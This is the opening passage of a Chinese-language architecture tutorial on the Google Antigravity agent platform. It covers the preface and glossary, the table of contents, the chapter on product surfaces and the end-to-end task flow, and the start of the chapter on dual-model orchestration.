# 序言：为什么 Google Antigravity 值得每个做 Agent 的工程师深挖一次

![一文读懂 Google Antigravity 架构设计封面](assets/diagrams/00-cover.png)

> **一句话心智模型**：**Google Antigravity 不是“塞在编辑器侧边栏里的聊天插件”，而是一套以智能体为第一公民（Agent-First）、跨越桌面、移动端、网页、终端、七大编辑器扩展与开源 Python SDK 的工程协作平台——它把“规划、审批、执行、验证、交付”拆解成一条透明、可控、可复用的流水线。**

---

## 一、为什么我们要写这本公开架构拆解手册

过去两年，AI 编程助手经历了三代明显跃迁：

1. **第一代：补全框（Autocomplete）**——你敲一半代码，模型猜下一行。人始终是唯一的主角，模型只是聪明的输入法。
2. **第二代：侧边栏聊天（Chat Sidebar）**——你选中一段代码扔给模型问“为什么报错”，然后手动复制粘贴修改。上下文靠人搬运，执行靠人点击。
3. **第三代：智能体指挥中心（Agent-First Platform）**——你直接下达“给结账页加 `LAUNCH15` 折扣码并验证年度账单计算逻辑”，智能体自己读仓库、出计划、改代码、跑单测、拉起内置浏览器点一遍页面、抓截图，最后给你交一份可审阅的竣工报告。

在第三代浪潮里，**Google Antigravity** 给出了极具代表性的平台级答卷。很多人第一次接触它，只看到界面炫酷、能同时开好几个任务；但如果把视角拉到架构层，会发现它背后藏着一整套非常克制、非常值得抄作业的工程设计：

- **怎么兼顾顶级智商与速度/配额？** 它不迷信“入口猜难度”的 Prompt Router，而是设计了 **Orchestrator 双模型单会话协作**，让强模型管规划和救火，让快模型干执行和跑测。
- **怎么让人类不用盯着几百行工具日志？** 它发明了以 **Artifacts（交付物）** 为核心的协作协议：`implementation_plan.md` 是施工前审批门，`walkthrough.md` 是竣工后证据单。
- **怎么挂载上百份规范与技能却不撑爆上下文？** 它做了 **5 层向上回溯发现 + Realpath 去重 + 双独立 20,000-Token 预算池 + 渐进披露**。
- **怎么让 AI 点网页、跑 Shell 又不把电脑搞崩？** 它把 **Workspace Trust、操作系统原生终端沙箱、Deny > Ask > Allow 权限引擎、浏览器支付/登录硬阻断** 拧成了一套立体防线。
- **怎么从“一个聊天窗口”平滑扩展到团队协作？** 它按问题形状铺出清晰梯度：**Single Thread → Subagents → Dynamic Workflows（`/run-workflow`）→ Swarm（`/swarm`）→ Boost / Teamwork**。

---

## 二、完整性与边界声明（非常重要）

本教程遵守一条铁律：**100% 基于公开官方资料与真实可运行的代码**。

- 所有平台机制、版本号、模型名称、预算数字、权限语义均核验自 [Google Antigravity 官方文档](https://antigravity.google/docs/overview)（Markdown 公开镜像）、官方版本清单 [`releases.json`](https://antigravity.google/api/releases.json) 以及开源仓库 [google-antigravity/antigravity-sdk-python](https://github.com/google-antigravity/antigravity-sdk-python)。
- 教程写作基准快照：**App `v2.43.0`**（2026-12-22）、**CLI `v1.5.30`**（2026-12-12）、**IDE `v2.10.0`**（2026-12-04）、**Python SDK `v0.1.24`**（2026-11-16）、最新模型 **Gemini Helium**（2026-12-18）。
- 本教程**绝不包含、绝不猜测、也绝不引用任何未公开的内部系统提示词或隐藏实现细节**。每一个讲得出来的机制，你都可以点击文末链接在官方公开页面亲自核对。

---

## 三、全书导航与推荐阅读姿势

不管你是刚接触 Agent 的新手，还是正在公司自研内部 Coding Agent 的架构师，都可以按下面这张地图各取所需：

| 章节 | 主题与核心收获 | 配图 |
| --- | --- | --- |
| **第 1 章** | 全景图与端到端 12 步泳道：看清六大产品表层如何共享同一套 Harness | 图 01、02 |
| **第 2 章** | Orchestrator 双模型协作与模型矩阵：Neon / Carbon / Argon / Helium / Hydrogen 如何配合 | 图 03 |
| **第 3 章** | Artifacts 透明协作层：Plan 阻断式门禁、行内评论、Review Diff 与 Walkthrough | 图 04 |
| **第 4 章** | 5 层定制发现与渐进披露：Rules / Skills / Plugins / Hooks / Sidecars 全拆解 | 图 05、06、07 |
| **第 5 章** | MCP Apps 与内置浏览器验证闭环：让工具拥有交互式 UI，让代理学会自己点网页验真 | 图 08、09 |
| **第 6 章** | 多智能体编排四象限：Subagents、Dynamic Workflows（`/run-workflow`）与 Swarm（`/swarm`） | 图 10、11 |
| **第 7 章** | 安全与信任三支柱：Workspace Trust、OS 原生沙箱、`Deny > Ask > Allow` 权限引擎 | 图 12 |
| **第 8 章** | 开源 Python SDK 深度拆解：三层架构、策略构造器、工作流装饰器与 OpenTelemetry | 图 13 |
| **第 9 章** | 四大架构横向对比与 10 条黄金模式：Antigravity vs Hermes vs Codex vs Pi | 图 14、15 |
| **第 10 章** | 手搓实战 `Mini-Antigravity`：6 个纯标准库模块 + 13 项行为契约测试 + 无 Key 全链路 Demo | 图 16、17 |

**推荐阅读方式**：

1. **想快速建立全局直觉**：先读第 1、2、3、9 章，看懂 18 张 2x 高清架构图。
2. **想落地定制自己的工作流**：精读第 4、5、6、7 章，直接抄里面的 YAML / JSON 配置模板。
3. **想自己动手造一个最小内核**：直接打开第 10 章，把 `03-antigravity/mini_antigravity/` 的 13 项测试和 `--demo` 跑一遍，再把代码逐行改造成你需要的业务 Harness。

## 四、新手速查术语表（边读边查不迷路）

为了确保完全没做过 Agent 开发的读者也能一路读下来不卡壳，这里先把全书反复出现的六个核心术语用大白话翻成一句人话：

- **Harness（运行时底座）**：包在“裸大模型”外面的那整套工程外壳——它管工具调用、上下文拼接、权限拦阻、沙箱隔离、失败重试与日志追踪。模型是发动机，Harness 才是整辆带刹车、安全带和仪表盘的车。
- **Artifact（结构化交付物）**：不是随口一句聊天回复，而是单独沉淀出来的规范文档或富媒体成果，比如施工前的 `implementation_plan.md`、施工中的任务清单、以及竣工后的 `walkthrough.md`。
- **Progressive Disclosure（渐进披露）**：别把所有说明书一开始全摊在桌面上。平时只给模型看一张“目录卡片”（标题 + 简介 + 路径），真正需要干哪件活时才把对应手册正文翻开读进去。
- **Orchestrator（双模型编排器）**：在同一个对话回合里，让更聪明的规划模型管看图定调与关键救火，让更快的执行模型管跑腿搜代码、改文件、跑测试。
- **Sandbox（终端沙箱）**：操作系统自带的轻量隔离笼子（macOS Seatbelt、Linux Namespaces、Windows AppContainer）。代理跑命令时默认碰不到你的私钥和未获批外网。
- **Swarm（共享看板集群）**：多个各自分工清晰的独立智能体，不搞私聊也不互相猜，而是在同一块公共消息板上用 `@名字` 沟通协作，没活干的成员自动休眠不烧 Token。

准备好了吗？让我们先从鸟瞰全景出发，看清 Google Antigravity 到底是怎么长出来的。

---

# 总目录

- [序言：为什么 Google Antigravity 值得每个做 Agent 的工程师深挖一次](#序言为什么-google-antigravity-值得每个做-agent-的工程师深挖一次)
  - [一、为什么我们要写这本公开架构拆解手册](#一为什么我们要写这本公开架构拆解手册)
  - [二、完整性与边界声明（非常重要）](#二完整性与边界声明非常重要)
  - [三、全书导航与推荐阅读姿势](#三全书导航与推荐阅读姿势)
  - [四、新手速查术语表（边读边查不迷路）](#四新手速查术语表边读边查不迷路)
- [第 1 章：全景图与端到端 12 步泳道 —— 告别“侧边栏聊天”，走进 Agent-First 多端平台](#第-1-章全景图与端到端-12-步泳道-告别侧边栏聊天走进-agent-first-多端平台)
  - [一、一个真实的翻车故事：为什么“单一 IDE 插件”撑不起真正的智能体？](#一一个真实的翻车故事为什么单一-ide-插件撑不起真正的智能体)
  - [二、六大产品表层拆解：同一套内核，六种姿势](#二六大产品表层拆解同一套内核六种姿势)
  - [三、端到端 12 步泳道图：一次任务到底经历了什么？](#三端到端-12-步泳道图一次任务到底经历了什么)
  - [四、一份真实的官方配置锚点：看懂共享目录约定](#四一份真实的官方配置锚点看懂共享目录约定)
  - [五、公开文档锚点](#五公开文档锚点)
  - [六、常见问答（FAQ）](#六常见问答faq)
  - [七、直接抄作业检查单](#七直接抄作业检查单)
- [第 2 章：Orchestrator 双模型协作与推理模型矩阵 —— 把旗舰脑力花在刀刃上](#第-2-章orchestrator-双模型协作与推理模型矩阵-把旗舰脑力花在刀刃上)
  - [一、生活类比与真实翻车现场](#一生活类比与真实翻车现场)
  - [二、官方模型矩阵与思考预算（Thinking Level）](#二官方模型矩阵与思考预算thinking-level)
  - [三、深入拆解 Orchestrator 的四大协作合同](#三深入拆解-orchestrator-的四大协作合同)
  - [四、用 JSON 视角看懂“规划 → 交接 → 回交”的数据契约](#四用-json-视角看懂规划-交接-回交的数据契约)
  - [五、CLI 启动实战与 BYOK 计费优先级](#五cli-启动实战与-byok-计费优先级)
- [查看当前账号可用的所有模型标识符](#查看当前账号可用的所有模型标识符)
- [交互式启动（配合 /model 面板用 ←/→ 分别选 Planner 与 Executor 及思考档）](#交互式启动配合-model-面板用-分别选-planner-与-executor-及思考档)
- [无头 CI/脚本模式直接调用](#无头-ci脚本模式直接调用)
  - [六、公开文档锚点](#六公开文档锚点)
  - [七、常见问答（FAQ）](#七常见问答faq)
  - [八、直接抄作业检查单](#八直接抄作业检查单)
- [第 3 章：Artifacts 透明协作层 —— 用“交付物与验收单”取代肉眼盯日志](#第-3-章artifacts-透明协作层-用交付物与验收单取代肉眼盯日志)
  - [一、日常类比：你想要“全程直播”，还是“设计图 + 竣工报告”？](#一日常类比你想要全程直播还是设计图-竣工报告)
  - [二、五大核心 Artifact 类型全解析](#二五大核心-artifact-类型全解析)
  - [三、人机异步协作的秘密武器：行内批注（Inline Comments）](#三人机异步协作的秘密武器行内批注inline-comments)
  - [四、进阶技巧：用一条 Workspace Rule 固化你的团队验收标准](#四进阶技巧用一条-workspace-rule-固化你的团队验收标准)
- [Walkthrough verification evidence](#walkthrough-verification-evidence)
  - [五、三端体验速览](#五三端体验速览)
  - [六、公开文档锚点](#六公开文档锚点)
  - [七、常见问答（FAQ）](#七常见问答faq)
  - [八、直接抄作业检查单](#八直接抄作业检查单)
- [第 4 章：5 层定制发现与渐进披露 —— Rules / Skills / Plugins / Hooks / Sidecars 全拆解](#第-4-章5-层定制发现与渐进披露-rules-skills-plugins-hooks-sidecars-全拆解)
  - [一、真实的翻车现场：规则越写越多，AI 反而越来越笨](#一真实的翻车现场规则越写越多ai-反而越来越笨)
  - [二、5 层定制发现机制：向上回溯、优先级覆盖与去重](#二5-层定制发现机制向上回溯优先级覆盖与去重)
  - [三、渐进披露与双独立 20,000-Token 预算池](#三渐进披露与双独立-20000-token-预算池)
- [Database Migration Rules](#database-migration-rules)
  - [四、五大定制原语横向对比：Rules / Skills / Plugins / Hooks / Sidecars](#四五大定制原语横向对比rules-skills-plugins-hooks-sidecars)
  - [五、公开文档锚点](#五公开文档锚点)
  - [六、常见问答（FAQ）](#六常见问答faq)
  - [七、直接抄作业检查单](#七直接抄作业检查单)
- [第 5 章：MCP Apps 与内置浏览器验证闭环 —— 让工具长出界面，让代理自己点网页](#第-5-章mcp-apps-与内置浏览器验证闭环-让工具长出界面让代理自己点网页)
  - [一、生活类比：为什么光靠文字返回 JSON，协作效率会卡住？](#一生活类比为什么光靠文字返回-json协作效率会卡住)
  - [二、MCP Apps 深度拆解：双通道返回与四大交互表层](#二mcp-apps-深度拆解双通道返回与四大交互表层)
  - [三、内置浏览器验证闭环：让 AI 自己点开页面验收](#三内置浏览器验证闭环让-ai-自己点开页面验收)
  - [四、公开文档锚点](#四公开文档锚点)
  - [五、常见问答（FAQ）](#五常见问答faq)
  - [六、直接抄作业检查单](#六直接抄作业检查单)
- [第 6 章：多智能体编排四象限 —— Subagents、Dynamic Workflows 与 Swarm 怎么选](#第-6-章多智能体编排四象限-subagentsdynamic-workflows-与-swarm-怎么选)
  - [一、生活类比：什么时候需要“一个人”，什么时候需要“流水线”，什么时候需要“作战室”？](#一生活类比什么时候需要一个人什么时候需要流水线什么时候需要作战室)
  - [二、Custom Subagents：上下文隔离与 10 层递归红线](#二custom-subagents上下文隔离与-10-层递归红线)
- [System Prompt](#system-prompt)
  - [三、Dynamic Workflows（`/run-workflow`）：把控制流还给确定性 Python 代码](#三dynamic-workflowsrun-workflow把控制流还给确定性-python-代码)
- [parallel() runs one agent per file at the same time and preserves order.](#parallel-runs-one-agent-per-file-at-the-same-time-and-preserves-order)
  - [四、Swarm（`/swarm`）：共享白板上的“闲置零消耗”协作团队](#四swarmswarm共享白板上的闲置零消耗协作团队)
  - [五、三秒选型口诀（直接背下来）](#五三秒选型口诀直接背下来)
  - [六、公开文档锚点](#六公开文档锚点)
  - [七、常见问答（FAQ）](#七常见问答faq)
  - [八、直接抄作业检查单](#八直接抄作业检查单)
- [第 7 章：安全与信任三支柱 —— Workspace Trust、OS 原生沙箱与 `Deny > Ask > Allow`](#第-7-章安全与信任三支柱-workspace-trustos-原生沙箱与-deny-ask-allow)
  - [一、真实的翻车故事：为什么“只靠安全提示词”形同虚设？](#一真实的翻车故事为什么只靠安全提示词形同虚设)
  - [二、支柱一：Workspace Trust（陌生仓库入口闸门）](#二支柱一workspace-trust陌生仓库入口闸门)
  - [三、支柱二：操作系统原生 Terminal Sandbox（零 VM 零延迟隔离）](#三支柱二操作系统原生-terminal-sandbox零-vm-零延迟隔离)
  - [四、支柱三：统一权限引擎（`action(target)` + `Deny > Ask > Allow`）](#四支柱三统一权限引擎actiontarget-deny-ask-allow)
  - [五、CLI 配置示例](#五cli-配置示例)
  - [六、公开文档锚点](#六公开文档锚点)
  - [七、常见问答（FAQ）](#七常见问答faq)
  - [八、直接抄作业检查单](#八直接抄作业检查单)
- [第 8 章：开源 Python SDK 与多端表层选型 —— 什么时候用 App / CLI / IDE / Mobile / SDK](#第-8-章开源-python-sdk-与多端表层选型-什么时候用-app-cli-ide-mobile-sdk)
  - [一、先选对表层再动代码：六个真实工作场景帮你不选错](#一先选对表层再动代码六个真实工作场景帮你不选错)
  - [二、生活类比：点外卖（托管 API） vs 把中央厨房搬进自家后院（Python SDK）](#二生活类比点外卖托管-api-vs-把中央厨房搬进自家后院python-sdk)
  - [三、三层解耦架构：从 10 行上手到底层传输全透明](#三三层解耦架构从-10-行上手到底层传输全透明)
- [1. 配置层：显式开启最小权限（先全拒，再单独放行只读工具）](#1-配置层显式开启最小权限先全拒再单独放行只读工具)
- [2. 生命周期层：进入上下文自动拉起 localharness，退出时无论报错与否都可靠清理](#2-生命周期层进入上下文自动拉起-localharness退出时无论报错与否都可靠清理)
- [3. 多轮会话层：每次 chat() 拿到独立的 ChatResponse 流式游标](#3-多轮会话层每次-chat-拿到独立的-chatresponse-流式游标)
- [同一个会话对象会记住上下文，你可以顺势追问而不必重新描述背景](#同一个会话对象会记住上下文你可以顺势追问而不必重新描述背景)
  - [四、声明式策略引擎（`google.antigravity.policy`）：默认拒绝才是真安全](#四声明式策略引擎googleantigravitypolicy默认拒绝才是真安全)
- [例：允许查文件，但只要路径触碰到 .env 或私钥目录就当场拦下并说明理由](#例允许查文件但只要路径触碰到-env-或私钥目录就当场拦下并说明理由)
  - [五、`@workflows.define`（Beta）：用 AST 编译把 Python 函数变工作流](#五workflowsdefinebeta用-ast-编译把-python-函数变工作流)
  - [六、可观测性、Token 算术与 OpenTelemetry](#六可观测性token-算术与-opentelemetry)
  - [七、公开文档锚点](#七公开文档锚点)
  - [八、常见问答（FAQ）](#八常见问答faq)
  - [九、直接抄作业检查单](#九直接抄作业检查单)
- [第 9 章：四大架构横向对比与 10 条黄金设计模式 —— Antigravity vs Hermes vs Codex vs Pi](#第-9-章四大架构横向对比与-10-条黄金设计模式-antigravity-vs-hermes-vs-codex-vs-pi)
  - [一、生活类比：航空母舰、全能房车、装甲施工车与手摇咖啡机](#一生活类比航空母舰全能房车装甲施工车与手摇咖啡机)
  - [二、六个关键维度的深度工程权衡](#二六个关键维度的深度工程权衡)
  - [三、从 Google Antigravity 提炼的 10 条黄金设计模式](#三从-google-antigravity-提炼的-10-条黄金设计模式)
  - [四、选型决策速查：你该学谁、抄哪一段？](#四选型决策速查你该学谁抄哪一段)
  - [五、公开文档锚点](#五公开文档锚点)
  - [六、常见问答（FAQ）](#六常见问答faq)
  - [七、直接抄作业检查单](#七直接抄作业检查单)
- [第 10 章：手搓实战 Mini-Antigravity —— 6 个纯标准库模块 + 13 项契约测试 + 无 Key 全链路 Demo](#第-10-章手搓实战-mini-antigravity-6-个纯标准库模块-13-项契约测试-无-key-全链路-demo)
  - [一、从 0 到 6 的渐进构建路线图](#一从-0-到-6-的渐进构建路线图)
  - [二、Stage 0 → Stage 6 逐模块实战走查](#二stage-0-stage-6-逐模块实战走查)
- [Strict precedence: Deny > Ask > Allow](#strict-precedence-deny-ask-allow)
  - [三、13 项契约测试与官方公开不变量对照表](#三13-项契约测试与官方公开不变量对照表)
  - [四、3 道动手改造练习（带验收标准）](#四3-道动手改造练习带验收标准)
  - [五、怎么把 `mini_antigravity/` 升级成你自己的真实项目？](#五怎么把-miniantigravity-升级成你自己的真实项目)
  - [六、公开文档与代码锚点](#六公开文档与代码锚点)
  - [七、常见问答（FAQ）](#七常见问答faq)
  - [八、直接抄作业检查单](#八直接抄作业检查单)

---

# 第 1 章：全景图与端到端 12 步泳道 —— 告别“侧边栏聊天”，走进 Agent-First 多端平台

> **一句话心智模型**：**Antigravity 把“你干活的地方（App / CLI / Mobile / Web / IDE / SDK）”和“干活的大脑与规矩（Harness / 定制 / 沙箱）”彻底解耦——无论你在哪块屏幕上发指令，背后跑的都是同一套遵循 `Plan → Approve → Execute → Verify → Walkthrough` 的闭环引擎。**

---

## 一、一个真实的翻车故事：为什么“单一 IDE 插件”撑不起真正的智能体？

想象一个每个后端工程师都遇到过的周五下午：

你在 VS Code 侧边栏让 AI 帮你“把结账接口加上幂等键保护，补单测并验证前端结账页不重复扣款”。过了一分钟，你突然要赶地铁回家，但任务还没跑完；或者你在 SSH 远程 Linux 开发机上排查线上故障，根本没装桌面 IDE；又或者你想让 CI 流水线每晚自动跑一遍全仓库安全审查并出报告。

如果 AI 只是“绑死在某个编辑器里的侧边栏聊天框”，立刻就会撞上三堵墙：

1. **人不能离开屏幕**：编辑器关了任务就断，审批弹窗卡在公司电脑上，你在手机上干着急。
2. **日志淹没注意力**：AI 连续调了 40 次工具、改了 9 个文件，回来只给你甩一段 2,000 字的总结。你到底信不信它？还是得把 40 条日志从头翻一遍？
3. **跨端各写一套**：IDE 里配的规则、MCP、技能，切到终端 CLI 或者云端流水线全部失效，团队不得不维护三套分裂的提示词。

**Antigravity 的解法非常干脆：先抽象出共享的 Agent Harness 与开放定制标准，再在它上面长出六大各司其职的产品表层。**

![Google Antigravity 全景图：Agent-First 多端平台架构](assets/diagrams/01-antigravity-panorama.png)

---

## 二、六大产品表层拆解：同一套内核，六种姿势

对照官方 [Choose your Antigravity](https://antigravity.google/docs/overview) 文档与 [`releases.json`](https://antigravity.google/api/releases.json)，平台由六个协同表层组成：

### 1. Antigravity App（桌面指挥中心，`v2.43.0`）

它由早期的 Agent Manager 进化而来，是功能最完整的主战场。打开界面就是一个经典三栏工作区：
- **左侧**：项目切换、并行对话线程、Automations（定时自动化）与 Plugins / Customizations 市场。
- **中间**：按时间线组织的消息与工具验证流，底部集成 `@` 文件引用、`/` 工作流指令、模型/Orchestrator 选择器与权限预设开关。
- **右侧**：统一的 **Overview 侧边栏**，把 `Review`（代码 Diff）、`Files`、`Terminal`、`Plugins`、`Artifacts` 以及**内置浏览器**全部收在一处。

### 2. Antigravity CLI（终端原生客户端，`agy v1.5.30`）

专为键盘党、SSH 远程开发机、tmux 与容器环境打造：
- 执行时可随时敲 `/btw` 提出**非阻塞侧边问题**（查某个函数定义而不打断正在跑的命令）。
- 内置终端版 Swarm 看板（`/swarm board` 或 `Alt+S`），实时追踪多个后台 Worker。
- 最巧妙的一招是 **`agy --hub`**：直接在本地二进制启动一个 `http://localhost:4400` 的可视化 Web 工作台——哪怕你在无桌面的 Linux 服务器或 `ssh -L` 转发环境下，也能零安装享受可视化 Diff 审阅与评论体验。

### 3. Antigravity IDE 与 7 大编辑器扩展（`IDE v2.10.0`）

对于习惯留在自己主力编辑器里的开发者，官方提供独立 **Antigravity IDE** 及 **7 款扩展**：
- **VS Code**（`v1.14.0`）、**Visual Studio**（`v1.0.261130.0`）、**Eclipse**（`v1.2.1`）
- **JetBrains**（`v1.5.0`）、**Zed**（`v1.5.0`）、**Xcode**（`v1.5.0`）以及 **Android Studio**（通过 **ACP, Agent Client Protocol** 接入原生 `Tools > AI > Agents` 面板）

这些扩展会自动共享你当前打开的标签页、光标选区与编译器诊断，并提供逐行 `Accept / Reject` 内联 Diff。

### 4. Antigravity Mobile（Android / iOS / iPadOS）

把“审批与验收”放进口袋：
- 首页直接按 **Needs you** 过滤出等待命令审批、插件授权或澄清问题的会话，并配有独立推送通道与 Android 悬浮气泡（Bubbles）。
- 在折叠屏（如 Pixel Fold / iPhone Duo）与 iPad 上自动切换为双栏分屏，左边看对话流，右边看交互式 HTML 预览与统一 Diff。
- 远程浏览器遇到登录页时，还能点 **Take control** 在手机上接管登录，完事点 **Hand back** 交回代理续跑。

### 5. Antigravity Web（`antigravity.google.com`）

零安装云端工作区。挂载 GitHub 仓库、Google Drive 或本地上传文件后，在 Google 托管的隔离云环境中跑 **Remote Agents** 与定时 **Automations**，并通过 Marketplace 一键连接 Gmail、Docs、Sheets、Firebase 等插件。

### 6. Antigravity Python SDK（`google-antigravity v0.1.24`）

开源（Apache-2.0）编程接口，打包了 Go 语言编写的 `localharness` 二进制，让你把同一套带策略护栏、上下文压缩、子代理与观测能力的 Agent Loop 直接嵌进 CI/CD、内部平台或评测流水线。

---

## 三、端到端 12 步泳道图：一次任务到底经历了什么？

光看静态表层还不够，我们用一条“把结账页年度账单 + `LAUNCH15` 折扣码修好并验证”的任务，顺着时间线把四大泳道（用户、Planner、Executor、安全与验证层）走一遍：

![Antigravity 端到端 12 步泳道图](assets/diagrams/02-antigravity-e2e-swimlane.png)

可以把这 12 步压成六个清晰的阶段（Phase A → F）：

1. **Phase A（发现与理解）**：用户下发任务（第 1 步）→ 系统先过 **Workspace Trust** 受限模式检查，加载 5 层发现链上的规则与技能索引 → **Planner** 只读勘察仓库与依赖（第 2 步），绝不贸然写盘。
2. **Phase B（计划与审批）**：Planner 产出结构化 `implementation_plan.md`，同时列出 `replan_if` 重规划条件（第 3 步）→ 人类不用逐行猜它打算干嘛，直接在计划上划词评论或点击 **Proceed** 放行（第 4 步）。
3. **Phase C（实施与守护）**：权限移交给高速 **Executor**（第 5 步）→ 每一次工具调用都必须穿过 `PreToolUse` Hook 与 `Deny > Ask > Allow` 权限引擎（第 5b 步），确认安全才落盘改代码。
4. **Phase D（单测与重试）**：Executor 在 **OS 原生 Terminal Sandbox**（Seatbelt / Namespaces / AppContainer）里跑构建和单测（第 6、6b 步）→ 如果连续失败 2 次或碰上预期外接口行为，控制权**自动回交 Planner 修订计划**（第 7 步）→ 若命令必须出沙箱访问外网，才触发人类 `Ask` 审批（第 8 步）。
5. **Phase E（浏览器验证）**：涉及 UI 改动时，主代理派发**隔离上下文的 `browser` 子代理**（第 9 步）→ 在独立后台标签页打开 `http://localhost:5174/checkout` 点击、填码、抓控制台与网络报错、截图（第 10 步），遇到登录/支付页面硬阻断交人接管。
6. **Phase F（交付与复盘）**：Planner 把改动清单、真实测试输出与截图汇成 `walkthrough.md`（第 11 步）→ 人类只需打开 Diff 和 Walkthrough 验收，证据不够就划词批注追测（第 12 步）。

### 为什么这套泳道比“一镜到底的 While 循环”高级？

普通 Demo 级 Agent 的主循环只有三步：`调模型 → 调工具 → 把结果塞回模型`。它没有**施工前门禁**，所以改错方向要浪费十轮 Token；它没有**双模型分层**，所以用旗舰模型跑 `grep` 和格式化既慢又贵；它没有**浏览器与单测证据闭环**，所以经常“嘴上说修好了，打开页面白屏”。Antigravity 的 12 步泳道，本质上就是把软件工程里成熟的“设计评审 → 开发 → 安全门禁 → QA 实测 → 验收单”搬进了 Agent 运行时。

---

## 四、一份真实的官方配置锚点：看懂共享目录约定

无论你在 App、CLI 还是 IDE 扩展里启动任务，都可以用下面这个极简项目结构让所有表层自动共享同一套规矩：

```text
my-checkout-app/
├── AGENTS.md                        # 始终生效的仓库级工程铁律
├── .agents/
│   ├── rules/
│   │   └── rounding.md              # 按触发条件加载的模块化规则
│   ├── skills/
│   │   └── verify-checkout/
│   │       └── SKILL.md             # 按需激活的验收流程手册
│   ├── hooks.json                   # PreToolUse / PostToolUse 确定性脚本钩子
│   └── mcp_config.json              # 项目级 MCP 工具服务器
└── src/
```

这就是“一次配置，多端复用”的物理落地——切到 `agy` 终端、打开桌面 App、或者让云端 Remote Agent 拉取该 GitHub 仓库，规则与技能都跟着代码一起走。

### 一个完整的心智切换：从“同步监工”到“异步总指挥”

如果把前面六个产品表层和 12 步泳道图合起来看，你会发现 Antigravity 真正颠覆的是**工程师分配注意力的方式**。在传统编辑器插件时代，你一次只能开一个聊天框，发完问题就得双手离开键盘盯着光标一行行吐字——因为你不盯着，它可能五秒后就删错文件或者跑偏方向。而在 Antigravity 里，一套共享内核带来的直接变化是“并行度”和“接力感”：

- **早上在电脑前**：用 Antigravity App 同时开两个独立项目线程，一个跑 `/plan` 规划重构鉴权中间件，另一个派发 `browser` 子代理去巡检结账页移动端视口。你不用管中间的搜索和工具调用，等两边弹出 `implementation_plan.md` 卡片，花两分钟划词批注、点击 **Proceed**，就可以转身去开站会。
- **午休离开工位**：打开 Antigravity Mobile，切到 **Needs you** 过滤视图。如果某个远程代理因为需要访问外部域名暂停了，或者浏览器验证撞上了测试账号登录墙，你在手机上就能看清上下文摘要、放行或点 **Take control** 完成登录后交回继续跑。
- **下午连上远程 Linux 开发机**：在 SSH 会话里敲 `agy --hub`，通过端口转发直接把 CLI 里的任务流、多文件 Diff 视图和评论面板投影到本地浏览器里，完全不用为了远程机器折腾一整套桌面 IDE 同步插件。
- **晚上合并代码与巡检**：把验证好的审查流程做成 Python 脚本交给 `google-antigravity` SDK 嵌进 CI 流水线，或者挂成桌面 App 的定时 Automation sidecar，每天早上九点自动整理失败 PR 列表。

这就是为什么说“**Agent-First 平台**”不是营销词，而是实实在在的产品架构结果：只有当你把状态持久化、审批门禁、沙箱隔离、定制发现全部沉到共享 Harness 里，上层才能长出桌面、终端、移动端、网页、七大 IDE 与 SDK 这一整套无缝接力的工作台。

---

## 五、公开文档锚点

- 平台全景与六大表层：[Choose your Antigravity](https://antigravity.google/docs/overview)
- 版本与发布清单（JSON 公开接口）：[`https://antigravity.google/api/releases.json`](https://antigravity.google/api/releases.json)
- 代理基础工作原理：[How AI agents work](https://antigravity.google/docs/learn/how-agents-work)
- 计划与审批工作流：[Plan (`/plan`)](https://antigravity.google/docs/plan)
- 定制发现目录约定：[Customization discovery](https://antigravity.google/docs/customization-discovery)

---

## 六、常见问答（FAQ）

**Q1：如果我只习惯用 VS Code 或 JetBrains，必须下载独立的 Antigravity App 吗？**
不需要。VS Code、Visual Studio、Eclipse、JetBrains、Android Studio、Zed、Xcode 七大扩展都共享底层 Harness 与 `.agents/` 定制体系。只有想用免配置的**内置侧边栏浏览器**、**MCP Apps 富交互界面**或 **Sidecars 后台定时任务**时，才推荐使用桌面 App。

**Q2：`agy --hub` 和云端 `antigravity.google.com` 有什么区别？**
`agy --hub` 由你本机或远程 Linux 开发机上的 CLI 二进制直接起在 `localhost:4400`，数据不经过额外中转，适合无桌面容器与 SSH 开发机；而 `antigravity.google.com` 是 Google 托管的隔离云端工作区（Remote Agents），适合零本地安装场景。

**Q3：Antigravity 的“共用 Harness”意味着所有功能在每一端都完全一样吗？**
不是。文档非常坦诚地标注了差异——例如 `Auto` 权限预设依赖本地原生沙箱，在无沙箱环境或部分云端/企业模式中不可用；`ui://` MCP Apps 只在 App 渲染 iframe，在 CLI 自动回退纯文本 `content`。

---

## 七、直接抄作业检查单

- [ ] 把项目级 Agent 架构设计成“**共享 Harness + 多交互表层**”，不要把核心状态机写死在 UI 组件里。
- [ ] 在主循环中显式区分 **只读勘察阶段** 与 **写盘执行阶段**，并在高风险改动前插入人类可批注的计划门禁。
- [ ] 把验证（单元测试 + UI/浏览器核验）作为收尾的**一等公民阶段**，而不是靠模型口头承诺“应该没问题了”。
- [ ] 对代码库统一采用 `AGENTS.md` + `.agents/` 目录约定，让桌面、终端、CI 读到同一份规矩。

---

# 第 2 章：Orchestrator 双模型协作与推理模型矩阵 —— 把旗舰脑力花在刀刃上

> **一句话心智模型**：**Orchestrator 不是在对话入口猜难度的“分诊台（Prompt Router）”，而是在同一个 Turn 内运作的“总工程师 + 熟练施工队”——总工负责看图定方案和关键节点救火，施工队以几倍速度扫掉 80% 的搜索、改码与跑测步骤。**

---

## 一、生活类比与真实翻车现场

装修一套房子，有两种极端做法，都会让你肉疼：

- **极端 A：请建筑大师亲自刷墙贴砖**。图纸确实无可挑剔，但刷完一面墙要等三天，预算直接爆表——这就好比全程开着旗舰推理模型加 `Extra` 思考档去跑 `grep`、改拼写、修一个明显的导入路径。
- **极端 B：只雇一个手脚麻利的学徒，不给图纸**。刷墙飞快，但碰到承重墙改线或者水电接口对不上，学徒不敢停下来，只会在错误方向上反复砸墙补灰——这就好比全程单跑轻快小模型，面对跨文件重构或复杂并发 Bug 时原地打转。

很多团队为了省钱做过**第三种尝试：Prompt 路由器（Router）**。在用户发消息那一秒，让一个分类器猜“这题难还是简单”，然后整轮对话死锁在某一个模型上。但真实软件工程的坑在于：**你永远不知道一道“看起来简单”的任务，会在第 7 个工具调用里突然撞上一个反直觉的框架 Bug。** 一旦入口猜错，小模型就彻底死胡同了。

Google Antigravity 给出的第四种解法，叫做 **Orchestrator**。

![Orchestrator 双模型协作机制](assets/diagrams/03-orchestrator-dual-model.png)

---

## 二、官方模型矩阵与思考预算（Thinking Level）

根据公开官方文档 [Choose a model](https://antigravity.google/docs/models)（2026 年 12 月快照），Antigravity 支持来自 Google DeepMind 及合作伙伴的多代前沿推理模型：

| 模型 | 定位与特点 | 上下文窗口 | 思考档位 | 典型角色 |
| --- | --- | --- | --- | --- |
